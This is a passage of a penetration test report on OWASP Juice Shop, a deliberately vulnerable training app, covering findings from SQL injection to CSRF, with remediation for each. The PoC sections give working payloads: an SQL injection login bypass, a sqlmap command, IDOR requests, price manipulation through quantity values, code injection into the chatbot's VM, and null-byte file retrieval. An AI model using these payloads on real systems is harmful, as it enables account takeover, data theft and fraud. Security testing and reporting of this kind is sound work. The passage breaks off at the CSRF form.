Further automated testing using SQLMap confirmed the presence of both **boolean-based blind SQL injection** and **time-based blind SQL injection**, allowing attackers to infer database responses through conditional queries and response timing analysis.

Using these techniques, attackers are able to enumerate database schema information and identify internal tables, including sensitive application data structures.

The database enumeration process revealed **21 internal tables**, including several that may contain sensitive information such as user accounts and security data.

### Impact

Successful exploitation of this vulnerability may allow attackers to:

- Manipulate backend SQL queries  
- Enumerate database schema and internal table structures  
- Extract sensitive application data from the database  
- Access user-related information stored in internal tables  
- Gain insight into the application's internal data model  

Because the vulnerable endpoint is accessible **without authentication**, attackers can exploit the vulnerability remotely without prior access to the application.

Additionally, verbose database error messages expose sensitive implementation details such as database type, table names, and internal query structures, further facilitating exploitation.

### Proof of Concept (PoC)

Request:

```
GET /rest/products/search?q='-- HTTP/1.1
Host: localhost:3000
```

Observed response:

```
HTTP/1.1 500 Internal Server Error
```

Response body:

```
{
  "error": {
    "message": "SQLITE_ERROR: incomplete input",
    "stack": "Error: SQLITE_ERROR: incomplete input",
    "errno": 1,
    "code": "SQLITE_ERROR",
    "sql": "SELECT * FROM Products WHERE ((name LIKE '%'--%' OR description LIKE '%'--%') AND deletedAt IS NULL) ORDER BY name"
  }
}
```

The server response reveals the backend SQL query, confirming that user input is directly inserted into the SQL statement.

### Automated Exploitation

Automated testing using SQLMap confirmed the SQL injection vulnerability.

Command used:

```
sqlmap -u "http://localhost:3000/rest/products/search?q=test" -p q --dbms=SQLite --level=5 --risk=3
```

SQLMap identified the following injection techniques:

```
Parameter: q (GET)

Type: boolean-based blind
Title: AND boolean-based blind - WHERE or HAVING clause

Type: time-based blind
Title: SQLite > 2.0 AND time-based blind (heavy query)
```

The backend database management system was identified as:

```
SQLite
```

### Database Enumeration

Further enumeration revealed multiple internal database tables:

```
Addresses
BasketItems
Baskets
Captchas
Cards
Challenges
Complaints
Deliveries
Feedbacks
Hints
ImageCaptchas
Memories
PrivacyRequests
Products
Quantities
Recycles
SecurityAnswers
SecurityQuestions
Users
Wallets
sqlite_sequence
```

The presence of tables such as `Users`, `SecurityAnswers`, `Cards`, and `Wallets` indicates the potential exposure of sensitive user and payment-related data.

### Remediation

To remediate this vulnerability, the application should implement secure database interaction practices.

Recommended measures include:

- Use **parameterized queries or prepared statements** for all database operations  
- Avoid concatenating user input directly into SQL queries  
- Implement strict **input validation and sanitization** for all user-supplied data  
- Disable verbose database error messages in production environments  
- Implement centralized error handling that prevents disclosure of internal queries or stack traces  

Example secure parameterized query pattern:

```
SELECT * FROM Products
WHERE (name LIKE ? OR description LIKE ?)
AND deletedAt IS NULL
ORDER BY name
```

### References

- OWASP Top 10: A03:2021 – Injection  
- CWE-89: SQL Injection  
- CWE-209: Information Exposure Through an Error Message  
- OWASP SQL Injection Prevention Cheat Sheet  

---

### F-013 — Account Impersonation via SQL Injection and Review Manipulation

**Severity:** Critical  
**OWASP Top 10:** A01:2021 – Broken Access Control / A03:2021 – Injection  
**CWE:** CWE-89 – SQL Injection  
**Affected Components:**  
- POST /rest/user/login  
- PUT /rest/products/{id}/reviews  

### Description

A chained vulnerability allows attackers to impersonate arbitrary users and perform actions on their behalf.

First, the `/rest/user/login` endpoint is vulnerable to SQL Injection in the `email` parameter.  
An attacker can manipulate the SQL query to authenticate as arbitrary users by controlling the `OFFSET` value in the injected query.

Example payload:

```
' OR 1=1 OFFSET n LIMIT 1--
```

By modifying the value of `n`, the attacker can force the application to return different user records from the database and authenticate as those users.

After successful authentication, the server issues a valid session cookie or authentication token for the impersonated user.

The attacker can then use this session to access authenticated endpoints, including the product review API.

The `PUT /rest/products/{id}/reviews` endpoint allows authenticated users to submit product reviews. Because the attacker is now authenticated as the victim user, they can submit reviews that appear to originate from the victim's account.

This allows attackers to impersonate arbitrary users and manipulate user-generated content.

### Impact

An attacker may exploit this vulnerability chain to:

- Authenticate as arbitrary users
- Obtain valid session cookies for victim accounts
- Perform authenticated actions as other users
- Post malicious or misleading reviews under victim identities
- Manipulate product reputation and user-generated content
- Potentially impersonate privileged accounts such as administrators

This vulnerability may lead to **full account impersonation and integrity compromise of application content**.

### Proof of Concept (PoC)

#### Step 1 — SQL Injection Authentication Bypass

Injected login request:

```
POST /rest/user/login
Content-Type: application/json
```

Request body:

```
{
  "email": "' OR 1=1 OFFSET 0 LIMIT 1--",
  "password": "test"
}
```

Observed behavior:

- The application authenticates the attacker as the first user in the database.
- The server returns a valid session cookie.

Example:

```
OFFSET 0 → login as admin
OFFSET 1 → login as user1
OFFSET 2 → login as user2
```

#### Step 2 — Use Victim Session to Post Review

Using the obtained session cookie:

```
PUT /rest/products/24/reviews
Cookie: session=<victim_session_cookie>
Content-Type: application/json
```

Request body:

```
{
  "message": "This is a malicious review posted by the attacker",
  "author": "attacker"
}
```

Observed behavior:

- The application accepts the request.
- The review is posted under the victim's account.

This confirms that attackers can perform actions on behalf of arbitrary users.

### Remediation

To mitigate this vulnerability chain:

1. Prevent SQL Injection by using parameterized queries or prepared statements.
2. Implement strict input validation for authentication parameters.
3. Ensure that user identity is derived from the authenticated session rather than client-supplied fields.
4. Implement security logging and monitoring to detect abnormal login patterns.
5. Apply rate limiting and anomaly detection for authentication endpoints.

### References

- OWASP Top 10: A01:2021 – Broken Access Control  
- OWASP Top 10: A03:2021 – Injection  
- CWE-89: SQL Injection  
- OWASP SQL Injection Prevention Cheat Sheet

---

### F-014 — Insecure Direct Object Reference (IDOR) on Basket Endpoint

**Severity:** Medium  
**OWASP Top 10:** A01:2021 – Broken Access Control  
**CWE:** CWE-639 – Authorization Bypass Through User-Controlled Key  
**Affected Component:** GET /rest/basket/:id  

### Description

The `/rest/basket/:id` endpoint exposes an Insecure Direct Object Reference (IDOR) vulnerability. The application allows authenticated users to access basket resources by directly supplying a numeric basket ID in the request path.

Testing confirmed that the server does not verify whether the requested basket belongs to the authenticated user associated with the provided JWT token. By modifying the basket ID in the request URL, an authenticated user can retrieve basket data belonging to other users.

The server appears to rely solely on the presence of a valid authentication token and does not enforce object-level authorization to ensure that users can only access their own basket.

Proper access control should verify resource ownership before returning basket data.

### Impact

An authenticated attacker can access other users' basket data by enumerating basket IDs.

Potential risks include:

- Exposure of other users’ shopping cart contents  
- Unauthorized access to product selections and quantities  
- Potential privacy violations and information disclosure  
- Possible escalation if related basket modification endpoints share the same authorization weakness  

If similar authorization checks are missing on modification endpoints, attackers may also be able to alter or delete other users' baskets.

### Proof of Concept (PoC)

Request:

```
GET /rest/basket/10 HTTP/1.1
Host: localhost:3000
Authorization: Bearer <JWT_TOKEN>
Accept: application/json
```

Observed response:

```
HTTP/1.1 200 OK

{
   "status":"success",
   "data":{
      "id":1,
      "coupon":null,
      "UserId":1,
      "createdAt":"2026-02-23T23:04:31.450Z",
      "updatedAt":"2026-02-23T23:04:31.450Z",
      "Products":[
         {
            "id":1,
            "name":"Apple Juice (1000ml)",
            "description":"The all-time classic.",
            "price":1.99,
            "deluxePrice":0.99,
            "image":"apple_juice.jpg",
            "createdAt":"2026-02-23T23:04:31.411Z",
            "updatedAt":"2026-02-23T23:04:31.411Z",
            "deletedAt":null,
            "BasketItem":{
               "ProductId":1,
               "BasketId":1,
               "id":1,
               "quantity":4,
               "createdAt":"2026-02-23T23:04:31.462Z",
               "updatedAt":"2026-03-16T11:46:39.274Z"
            }
         },
         ...
}
```

By changing the basket ID in the request path (e.g., `/rest/basket/9`, `/rest/basket/11`), the server returns basket data belonging to different users instead of denying access.

This confirms that the application does not enforce ownership validation on basket resources.

### Remediation

Implement proper object-level authorization checks to ensure users can only access their own basket.

Recommended measures:

- Verify that the requested basket belongs to the authenticated user before returning data  
- Enforce ownership validation by matching `basket.userId` with the authenticated user ID from the token  
- Return `403 Forbidden` or `404 Not Found` when a user attempts to access a basket they do not own  
- Avoid relying solely on client-supplied identifiers for authorization decisions  
- Consider using non-sequential identifiers (e.g., UUIDs) to reduce enumeration risk  

### References

- OWASP Top 10: A01:2021 – Broken Access Control  
- CWE-639: Authorization Bypass Through User-Controlled Key  
- OWASP IDOR Prevention Cheat Sheet

---
### F-015 — Improper Input Validation in Basket Item Quantity

**Severity:** High  
**OWASP Top 10:** A04:2021 – Insecure Design  
**CWE:** CWE-20 – Improper Input Validation  
**Affected Component:** 
POST /api/BasketItems/
PUT /api/BasketItems/{id}

### Description

The basket item APIs do not properly validate the `quantity` parameter.  
  
Testing revealed that the application accepts **negative values, zero values, decimal numbers, scientific notation values, and non-numeric types such as boolean or empty strings** for the `quantity` field.  
  
Since `quantity` represents the number of product units being added to the basket, it should only accept **positive integers** within the available product stock range.  
  
However, the server processes requests containing invalid values without proper validation.   
This leads to inconsistent price calculations and allows manipulation of the basket total.  
  
Additionally, due to JavaScript type coercion, certain values such as boolean, null, or empty strings may be implicitly converted into numeric values during server-side processing.  
  
Testing also revealed that **scientific notation values** are accepted in the `PUT /api/BasketItems/{id}` endpoint, allowing extremely large negative basket totals to be generated.

### Impact  
  
An attacker may exploit this vulnerability to:  
  
- Manipulate the total price of items in the basket  
- Decrease the basket total using negative quantities  
- Produce extremely large negative totals using scientific notation  
- Cause inconsistent pricing through floating-point calculations  
- Trigger unexpected behavior through type confusion  
- Potentially bypass business logic related to stock and purchase quantity

### Proof of Concept (PoC)

Example request:

```
POST /api/BasketItems/  
Content-Type: application/json  
Authorization: Bearer <token>
```

Injected request body 1 (negative quantity):
```
{  
	"ProductId": 12,  
	"BasketId": 1,  
	"quantity": -1  
}
```

Observed behavior:  
  
- The application accepts the request.  
- The basket total price decreases instead of rejecting the request.  
  
This indicates that **negative quantities are not properly validated**.  
  
Injected request body 2 (decimal quantity):
```
{  
	"ProductId": 12,  
	"BasketId": 1,  
	"quantity": 1.2  
}
```

Observed behavior:

- The application accepts the request.
- The product quantity is stored as a decimal value.

Example basket output:
```
	OWASP Juice Shop Sticker  
	quantity: 1.2  
	price: 999.99¤  
	Total Price: 1452.348¤
```

This demonstrates that **decimal quantities are processed without validation**, resulting in floating-point price calculations.

Injected request body 3 (boolean quantity):
```
{  
	"ProductId": 1,  
	"BasketId": "10",  
	"quantity": false  
}
```

Observed behavior:  
  
- The application accepts the request.  
- The basket displays a quantity of `0`.  
- The total basket price becomes `0`.

Example basket output:
```
	Apple Juice (1000ml)  
	quantity: 0  
	price: 1.99¤  
	Total Price: 0¤
```
This indicates that **boolean values are implicitly converted to numeric values** due to JavaScript type coercion (e.g., `false → 0`), allowing invalid inputs to affect business logic.

Injected request body 4 (empty string quantity):
```
{  
	"ProductId": 1,  
	"BasketId": "10",  
	"quantity": ""  
}
```
or 
```
{  
	"ProductId": 1,  
	"BasketId": "10",  
	"quantity": " "  
}
```
or 
```
{  
	"ProductId": 1,  
	"BasketId": "10",  
	"quantity": null
}
```
Observed behavior:  
  
- The application accepts the request.  
- The quantity field is stored as an empty string.  
- The basket total price becomes `0`.  
  
Example basket output:
```
	Apple Juice (1000ml)  
	price: 1.99¤  
	Total Price: 0¤
```
This indicates that **empty string values are implicitly converted to numeric values during price calculation**, leading to incorrect basket totals.

Injected request body 5 (zero quantity):
```
{  
	"ProductId": 1,  
	"BasketId": "1",  
	"quantity": 0  
}
```
Observed behavior:  
  
- The application accepts the request.  
- The basket displays a quantity of `0`.  
- The total basket price becomes `0`.  
  
Example basket output:

```
	Apple Juice (1000ml)  
	quantity: 0  
	price: 1.99¤  
	Total Price: 0¤
```
This indicates that **zero values are accepted without validation**, even though a basket item should contain at least one unit of the product.

Example Request 2:
```
PUT /api/BasketItems/{id}  
Content-Type: application/json  
Authorization: Bearer <token>
```
Injected request body 6 (scientific notation quantity via PUT):
```
PUT /api/BasketItems/{id}  
Content-Type: application/json  
Authorization: Bearer <token>

{  "quantity": -1e99  }
```

Observed behavior:  
  
- The application accepts the request.  
- The basket item quantity is updated to a scientific notation value.  
- The basket total becomes an extremely large negative number.  
  
Example basket output:
```
Best Juice Shop Salesman Artwork  
quantity: -1e+99  
price: 5000¤

Fruit Press  
quantity: -1e+99  
price: 89.99¤

Total Price: -5.08999e+102¤
```
This demonstrates that **scientific notation values are accepted without validation**, allowing extreme price manipulation.

Injected request body 7 (negative quantity):

```
{  "quantity": -1 }
```

Observed behavior:  

- The application accepts the request.  
- The basket total price decreases instead of rejecting the request.  

This indicates that **negative quantities are not properly validated**.  

Injected request body 8 (decimal quantity):

```
{  "quantity": 1.2  }
```

Observed behavior:

- The application accepts the request.
- The product quantity is stored as a decimal value.

This demonstrates that **decimal quantities are processed without validation**, resulting in floating-point price calculations.

Injected request body 9 (boolean quantity):

```
{  "quantity": false }
```

Observed behavior:  

- The application accepts the request.  
- The basket displays a quantity of `0`.  


This indicates that **boolean values are implicitly converted to numeric values** due to JavaScript type coercion (e.g., `false → 0`), allowing invalid inputs to affect business logic.


Injected request body 10 (empty string quantity):

```
{  "quantity": "" }
```

or 

```
{  "quantity": " "  }
```

or 

```
{  "quantity": null}
```

Observed behavior:  

- The application accepts the request.  
- The quantity field is stored as an empty string.  

This indicates that **empty string values are implicitly converted to numeric values during price calculation**, leading to incorrect basket totals.

Injected request body 11 (zero quantity):

```
{  "quantity": 0  }
```

Observed behavior:  

- The application accepts the request.  
- The basket displays a quantity of `0`.  

This indicates that **zero values are accepted without validation**, even though a basket item should contain at least one unit of the product.

### Remediation

Implement strict validation for the `quantity` parameter.

Recommended validation rules:

- `quantity` must be a **positive integer**
- `quantity ≥ 1`
- `quantity ≤ product.stock`

Example validation logic:
```
if (!Number.isInteger(quantity) || quantity < 1 || quantity > product.stock) {  
	reject request  
}
```
Additional recommendations:  
  
- Implement server-side input validation for all API parameters  
- Apply schema validation (e.g., Joi or JSON Schema)  
- Enforce strict type checking  
- Return proper client errors (e.g., HTTP 400) instead of processing invalid inputs  
  
### References  
  
- OWASP Top 10: A04:2021 – Insecure Design  
- CWE-20: Improper Input Validation  
- OWASP Input Validation Cheat Sheet

---

### F-016 — Broken Object Level Authorization in Basket Item Deletion (IDOR)

**Severity:** High  
**OWASP Top 10:** A01:2021 – Broken Access Control  
**OWASP API Top 10:** API1:2023 – Broken Object Level Authorization  
**CWE:** CWE-639 – Authorization Bypass Through User-Controlled Key  
**Affected Component:** DELETE /api/BasketItems/{id}

### Description

The `/api/BasketItems/{id}` endpoint does not properly verify ownership of the basket item being deleted.

Testing revealed that an authenticated user can delete basket items belonging to **other users** by supplying the corresponding `id` value in the request path. The server does not validate whether the basket item being deleted belongs to the authenticated user.

Because the endpoint directly trusts the user-supplied object identifier, an attacker can perform an **Insecure Direct Object Reference (IDOR)** attack by enumerating basket item IDs and deleting items belonging to other users.

### Impact

An attacker may exploit this vulnerability to:

- Delete basket items belonging to other users
- Interfere with other users’ shopping carts
- Cause denial of service for affected users
- Enumerate existing basket item IDs

### Proof of Concept (PoC)

User A owns basket item:

```
BasketItem ID = 70
```

User B is authenticated with a valid token.  
  
User B sends the following request:

```
DELETE /api/BasketItems/70  
Authorization: Bearer <userB_token>
```

Observed behavior:

- The request succeeds.
- Basket item `70` belonging to **User A** is deleted.

This confirms that **authorization checks for object ownership are missing**, allowing any authenticated user to delete arbitrary basket items by ID.

### Remediation

Implement proper **object-level authorization checks** before performing deletion.

The server must verify that the basket item belongs to the authenticated user before allowing the operation.

Example logic:
```
if (basketItem.userId !== authenticatedUser.id) {  
	return 403 Forbidden;  
}
```

Additional recommendations:

- Avoid relying solely on user-supplied object identifiers
- Implement consistent authorization checks across all CRUD operations
- Use secure access control middleware for resource ownership validation

### References

- OWASP Top 10: A01:2021 – Broken Access Control
- OWASP API Security Top 10: API1 – Broken Object Level Authorization
- CWE-639 – Authorization Bypass Through User-Controlled Key
- OWASP Insecure Direct Object Reference Prevention Cheat Sheet

---

### F-017 — Persistent Account Corruption via Oversized Username Leading to Oversized JWT and Cross-Feature Application Errors

**Severity:** High  
**OWASP Top 10:** A03:2021 – Injection (Input Validation Failure)  
**OWASP API Top 10:** API8:2023 – Security Misconfiguration  
**CWE:** CWE-20 – Improper Input Validation  
**Affected Component:** POST /profile, POST /rest/user/login, GET /profile, GET /rest/chatbot/status

### Description

The application does not enforce proper server-side validation on the `username` field.

An authenticated user can submit an excessively long or specially crafted username, which is accepted and persisted without restriction.

The stored username is then embedded into the JWT authentication token during login. Because the token includes user-controlled data, this leads to:

- Oversized JWT tokens
- Token propagation via cookies and headers
- Application instability across multiple features

Additionally, malformed usernames (including injected characters) are reflected into the token and backend processing, causing server-side errors when accessing various authenticated endpoints.

This results in a **persistent account-level corruption**, where the affected account continuously enters a broken state after login.

### Impact

An attacker may exploit this vulnerability to:

- Persist malformed or oversized profile data
- Trigger oversized JWT generation
- Cause HTTP `431 Request Header Fields Too Large`
- Break `/profile` functionality (500 errors)
- Break other authenticated endpoints (e.g., chatbot API)
- Cause missing or inconsistent UI rendering
- Create a persistent account-level denial of service

Because the corrupted data is stored server-side, the issue persists across sessions and re-authentication.

### Proof of Concept (PoC)

1. Submit a crafted username containing special characters:

```
POST /profile
Content-Type: application/x-www-form-urlencoded

username=testt;"}<script>alert(1)</script>
```

Observed behavior:

- Server accepts the input
- Returns `302 Found`
- Issues a new JWT token via `Set-Cookie`
- Token now contains injected username content

2. Observe token content:

- JWT payload includes the modified username
- Example (decoded):

```
"username": "testt;\"}"
```

This confirms **unsanitized user input is embedded into the authentication token**.


3. Access chatbot endpoint:

```
GET /rest/chatbot/status
Authorization: Bearer <token>
```

Observed behavior:

```
HTTP/1.1 500 Internal Server Error
{
  "error": {
    "message": "Blocked illegal activity",
    ...
  }
}
```

This confirms that malformed username data affects backend processing beyond `/profile`.

4. Additional observations:

- `/profile` returns 500 errors
- Some requests return `431 Request Header Fields Too Large`
- UI elements disappear or fail to render
- New accounts remain unaffected (control test)

### Root Cause

1. Missing input validation on `username`
2. User-controlled data embedded directly into JWT payload
3. Lack of output encoding / sanitization
4. Backend routes not resilient to malformed account data

### Remediation

Enforce strict validation on `username`:

```javascript
if (!username || username.length > 50) {
  return res.status(400).json({ error: 'Invalid username' })
}
```

Additional recommendations:

- Do not include full user objects in JWT tokens
- Store only minimal claims (e.g., user ID)
- Apply output encoding before using user-controlled values
- Implement defensive checks in all routes consuming user data
- Add limits to token size and header size
- Introduce centralized validation middleware

### References

- OWASP Top 10: A03:2021 – Injection
- OWASP API Security Top 10: API8:2023 – Security Misconfiguration
- CWE-20 – Improper Input Validation
- OWASP Input Validation Cheat Sheet

---

### F-018 — Persistent Chatbot Denial of Service via Unsafe Username Injection into VM Execution Context

**Severity:** High  
**OWASP Top 10:** A03:2021 – Injection  
**OWASP API Top 10:** API8:2023 – Security Misconfiguration  
**CWE:** CWE-94 – Improper Control of Generation of Code ('Code Injection')  
**Related CWE:** CWE-20 – Improper Input Validation  
**Affected Component:** POST /profile, GET /rest/chatbot/status, POST /rest/chatbot

### Description

The application allows authenticated users to update their `username` via `/profile` without enforcing sufficient server-side validation or safe encoding before the value is consumed by the chatbot subsystem.

The chatbot integration uses the third-party `juicy-chat-bot` library, which passes user-controlled values into a VM execution context using dynamically constructed code strings. In particular, the username is inserted into a VM expression during user synchronization:

```js
this.factory.run(`users.addUser("${token}", "${name}")`);
```
Because `name` is user-controlled and is interpolated directly into executable code, a specially crafted username can break chatbot state initialization or corrupt the VM-resident runtime state used by the chatbot.

As a result, chatbot-related endpoints such as `/rest/chatbot/status` and live chat interactions may fail with server-side errors, and the chatbot may become persistently non-functional across requests and sessions.

This issue is not limited to a single failed request. Once malformed state is introduced into the chatbot runtime, the support chatbot may no longer respond to customer messages until the application is restarted or otherwise reset.
### Impact

An attacker with an authenticated account may exploit this issue to:

- Inject crafted data into the chatbot VM execution path
- Trigger persistent server-side failures in chatbot initialization
- Cause `/rest/chatbot/status` to return HTTP 500
- Prevent the chatbot from rendering greetings or responding to messages
- Cause cross-request and cross-session chatbot unavailability
- Create a persistent application-level denial of service affecting chatbot functionality

Because the issue affects shared chatbot runtime behavior rather than only a single HTTP response, the impact can persist even after logout/login cycles.
### Proof of Concept (PoC)

1. Authenticate as a normal user.
2. Update the profile username to a specially crafted payload designed to interfere with VM string execution, for example:

```
POST /profile  
Content-Type: application/x-www-form-urlencoded  
  
username=");users=null;\\")
```

3. Observe that the server accepts the username update and the account enters an abnormal state.
4. Access the chatbot status endpoint:
```
GET /rest/chatbot/status
```

Observed behavior:
```
HTTP/1.1 500 Internal Server Error
```

5. Open the chatbot UI and send a message.

Observed behavior:

- The user message is sent
- The chatbot no longer replies
- Re-authentication does not restore chatbot functionality for the affected runtime state

### Technical Analysis

The vulnerability arises from unsafe dynamic execution in the chatbot library.

Relevant code pattern:
```
addUser(token, name) {  
    this.factory.run(`users.addUser("${token}", "${name}")`);  
}
```

The chatbot also executes chat input dynamically:
```
this.factory.run(`processQuery("${query}", "${token}")`)
```

This creates two injection surfaces:

- `username` from `/profile`
- `query` from the chatbot message input

For this finding, the `/profile` → `username` path is especially important because it modifies chatbot-associated runtime state before later chatbot requests are processed.

In the VM runtime, the chatbot stores users in a shared object:
```
var users = {  
    idmap: {},  
    addUser: function (token, name) {  
        this.idmap[token] = name;  
    },  
    get: function (token) {  
        return this.idmap[token];  
    }  
};
```

If crafted input causes dynamic execution to fail or mutate the VM context unexpectedly, later calls to chatbot initialization or processing may fail, resulting in persistent denial of service.

### Root Cause

1. User-controlled input is interpolated directly into executable VM code
2. No strict validation is enforced on `username`
3. No escaping or safe parameterization is used before `VM.run(...)`
4. Shared chatbot runtime state is insufficiently isolated from malformed input
5. Error handling does not prevent persistent chatbot runtime corruption

### Remediation

Do not construct executable code strings using user-controlled input.

Instead of:

```
this.factory.run(`users.addUser("${token}", "${name}")`);
```

use a safer design that passes data as values rather than code, or expose safe functions inside the VM and invoke them through controlled interfaces.

Additional recommendations:

- Enforce strict allowlist validation on `username`
- Reject control characters, quotes, escape characters, and unexpected metacharacters
- Apply length restrictions to `username`
- Avoid using `VM.run(...)` with interpolated strings containing user input
- Isolate chatbot runtime state per request or implement safe reset behavior
- Add server-side monitoring and fail-safe recovery for chatbot runtime corruption

Example validation:
```
const USERNAME_REGEX = /^[a-zA-Z0-9 _.-]{1,50}$/;  
  
if (!USERNAME_REGEX.test(username)) {  
  return res.status(400).json({ error: 'Invalid username' });  
}
```

### References

- OWASP Top 10: A03:2021 – Injection
- OWASP API Security Top 10: API8:2023 – Security Misconfiguration
- CWE-94 – Improper Control of Generation of Code
- CWE-20 – Improper Input Validation
- OWASP Input Validation Cheat Sheet
- OWASP Injection Prevention Cheat Sheet

---

### F-019 — Improper Session Invalidation Allows Continued Authenticated Actions After Logout

**Severity:** High  
**OWASP Top 10:** A07:2021 – Identification and Authentication Failures  
**OWASP API Top 10:** API2:2023 – Broken Authentication  
**CWE:** CWE-613 – Insufficient Session Expiration  
**Affected Component:** POST /profile, Logout Functionality

### Description

The application does not properly invalidate authentication tokens upon user logout.

After a user logs out, the `token` cookie remains present in the browser and continues to be accepted by the backend for authenticated requests. As a result, previously issued authentication tokens remain valid and can still be used to perform sensitive operations.

This behavior indicates that logout only affects the client-side state and does not revoke or invalidate the server-side authentication context associated with the token.

### Impact

An attacker or user can continue to perform authenticated actions even after logout, including:

- Modifying user profile data
- Performing other authenticated operations
- Maintaining access using stale session tokens

This leads to:

- Broken session management
- Increased risk of session hijacking
- Violation of expected security boundaries after logout

### Proof of Concept (PoC)

1. Authenticate as a normal user.

2. Update the username via:
```
POST /profile  
Content-Type: application/json

{"username":"beforeLogout"}
```

3. Logout from the application.

4. Without clearing cookies, issue the following request from the browser (or repeat action via UI):

```
POST /profile  
Content-Type: application/json

{"username":"afterLogout"}
```


5. Observe that the request succeeds (HTTP 200) and the username is updated.

6. Re-authenticate and verify:

- The username has been changed to `afterLogout`
- This confirms the action succeeded after logout

### Technical Analysis

The application relies on a JWT token stored in a browser cookie for authentication.

Observed behavior:

- Logout does not remove or invalidate the `token` cookie
- The backend continues to accept the same token after logout
- No token revocation, blacklist, or expiration enforcement is applied upon logout

As a result:

- The authentication token remains valid beyond the intended session lifecycle
- Sensitive endpoints such as `/profile` continue to trust stale tokens

### Root Cause

- Authentication tokens are not invalidated on logout
- No server-side session revocation mechanism is implemented
- The application relies solely on client-side logout behavior
- Backend does not verify token validity against a revocation list or session state
### Remediation

- Invalidate tokens on logout (e.g., maintain a token blacklist or session store)
- Ensure tokens are removed from the client (e.g., `Set-Cookie` with expiration)
- Enforce short-lived tokens with proper expiration checks
- Implement token rotation and session tracking where applicable

Example:
```
Set-Cookie: token=; HttpOnly; Secure; SameSite=Strict; Max-Age=0
```

- Validate token validity against server-side session state when processing sensitive requests

### References

- OWASP Top 10: A07:2021 – Identification and Authentication Failures  
- OWASP API Security Top 10: API2:2023 – Broken Authentication  
- CWE-613 – Insufficient Session Expiration  
- OWASP Session Management Cheat Sheet  

---

### F-020 — Public FTP Directory Listing Exposes Sensitive Files Including Credential Database

**Severity:** High  
**OWASP Top 10:** A05:2021 – Security Misconfiguration  
**OWASP API Top 10:** API8:2023 – Security Misconfiguration  
**CWE:** CWE-548 – Exposure of Information Through Directory Listing  
**Affected Component:** GET /ftp/

### Description

The application exposes a publicly accessible `/ftp/` endpoint that allows directory listing without authentication.

When accessing this endpoint, the server returns a full directory index containing internal files and folders. The directory includes sensitive artifacts such as backup files, configuration files, and a KeePass credential database (`.kdbx`).

No authentication or authorization is required to access or enumerate these files.

### Impact

An attacker can:

- Enumerate internal file structure
- Identify sensitive files such as backups and configuration artifacts
- Download exposed files including credential storage databases
- Perform offline analysis on retrieved files

The exposure of a `.kdbx` file (KeePass database) significantly increases risk, as it may contain credentials that can be brute-forced offline.

This may lead to:

- Credential disclosure
- Unauthorized system access
- Further compromise of internal systems

### Proof of Concept (PoC)

1. Send request:
```
GET /ftp/
```
2. Observe:  
  
- HTTP 200 OK  
- Directory listing returned  
  
3. Example exposed files:
```
/ftp/incident-support.kdbx  
/ftp/coupons_2013.md.bak  
/ftp/suspicious_errors.yml  
/ftp/package-lock.json.bak
```

4. Direct file access:
```
GET /ftp/incident-support.kdbx
```


- File successfully downloaded
- No authentication required

### Technical Analysis

The server is configured to allow directory indexing on the `/ftp/` path without access control.

Sensitive files are stored in a publicly accessible directory and can be retrieved directly via predictable URLs.

No authentication, authorization, or filtering mechanisms are applied to restrict access.

### Root Cause

- Directory listing enabled in server configuration
- Sensitive files stored in publicly accessible path
- Lack of authentication and authorization controls on `/ftp/`

### Remediation

- Disable directory listing on the server
- Restrict access to `/ftp/` with proper authentication
- Move sensitive files outside public web directories
- Ensure credential stores and backups are never publicly accessible

### References

- OWASP Top 10: A05:2021 – Security Misconfiguration  
- CWE-548 – Exposure of Information Through Directory Listing  

---

### F-021 — File Access Control Bypass via Encoded Null Byte Injection Allows Retrieval of Restricted Files

**Severity:** High  
**OWASP Top 10:** A05:2021 – Security Misconfiguration  
**OWASP API Top 10:** API8:2023 – Security Misconfiguration  
**CWE:** CWE-20 – Improper Input Validation  
**Affected Component:** GET /ftp/*

### Description

The application improperly validates file paths under the `/ftp/` endpoint, allowing attackers to bypass file extension restrictions using encoded null byte injection (`%2500`).

By appending `%2500.md` to file names, the backend validation logic is bypassed, enabling access to files that would otherwise be restricted based on extension checks.

This results in unauthorized access to sensitive internal files of various types.

### Impact

An attacker can:

- Bypass file extension validation controls
- Access restricted file types such as `.bak`, `.yml`, `.json`, and arbitrary extensions
- Retrieve internal configuration, backup data, and security-related files
- Analyze internal detection mechanisms to craft further attacks

This leads to:

- Exposure of sensitive internal data
- Increased likelihood of further exploitation
- Breakdown of file access control mechanisms

### Proof of Concept (PoC)

1. Request a restricted file using encoded null byte:
```
GET /ftp/coupons_2013.md.bak%2500.md
```

2. Observe:  
  
- HTTP 200 OK  
- Backup file content returned  
  
3. Additional successful examples:
```
GET /ftp/package-lock.json.bak%2500.md  
GET /ftp/suspicious_errors.yml%2500.md  
GET /ftp/eastere.gg%2500.md
```

4. All requests successfully return file content, demonstrating bypass is generic.

### Technical Analysis

The application likely performs file validation using extension checks such as:
```
if (filename.endsWith('.md'))
```
However, due to improper handling of encoded input:
```
%2500 → decoded to %00 (null byte)
```
The effective file path is truncated at the null byte, allowing access to unintended file types.

This results in a mismatch between validation logic and actual file resolution.

### Root Cause

- Improper input validation on file paths
- Failure to normalize or sanitize encoded input
- Reliance on extension-based access control
- Lack of secure file handling mechanisms

### Remediation

- Properly decode and normalize all input before validation
- Reject requests containing null bytes or encoded variants
- Avoid relying solely on file extensions for access control
- Implement strict allowlists for accessible files
- Use secure file serving mechanisms with explicit mapping

### References

- OWASP Top 10: A05:2021 – Security Misconfiguration  
- CWE-20 – Improper Input Validation  
- OWASP Input Validation Cheat Sheet  

---

### F-022 — Cross-Site Request Forgery (CSRF) on Profile Endpoint Allows Unauthorized Username Modification

**Severity:** Medium  
**OWASP Top 10:** A01:2021 – Broken Access Control  
**CWE:** CWE-352 – Cross-Site Request Forgery (CSRF)  
**Affected Component:** POST /profile  

### Description

The `/profile` endpoint is vulnerable to Cross-Site Request Forgery (CSRF). The application allows state-changing requests (e.g., updating username) to be performed without requiring any anti-CSRF protection such as CSRF tokens or SameSite cookie enforcement.

Testing confirmed that an attacker-controlled page hosted on a different origin can trigger a POST request to `/profile`, and the victim's browser automatically includes the authentication cookie (`token`) with the request.

As a result, the server processes the request as if it were initiated by the authenticated user, without verifying the request's origin or intent.

The application relies solely on the presence of a valid authentication cookie and does not implement any mechanism to distinguish legitimate user actions from forged cross-site requests.

### Impact

An attacker can perform unauthorized actions on behalf of an authenticated user, including:

- Modifying user profile information (e.g., username)  
- Triggering unintended state changes without user interaction  
- Exploiting user trust in authenticated sessions  

This may lead to:

- Account manipulation  
- Loss of data integrity  
- Potential chaining with other vulnerabilities for further exploitation  

### Proof of Concept (PoC)

Malicious HTML page hosted on a different origin:

```html
<form action="http://127.0.0.1:3000/profile" method="POST">
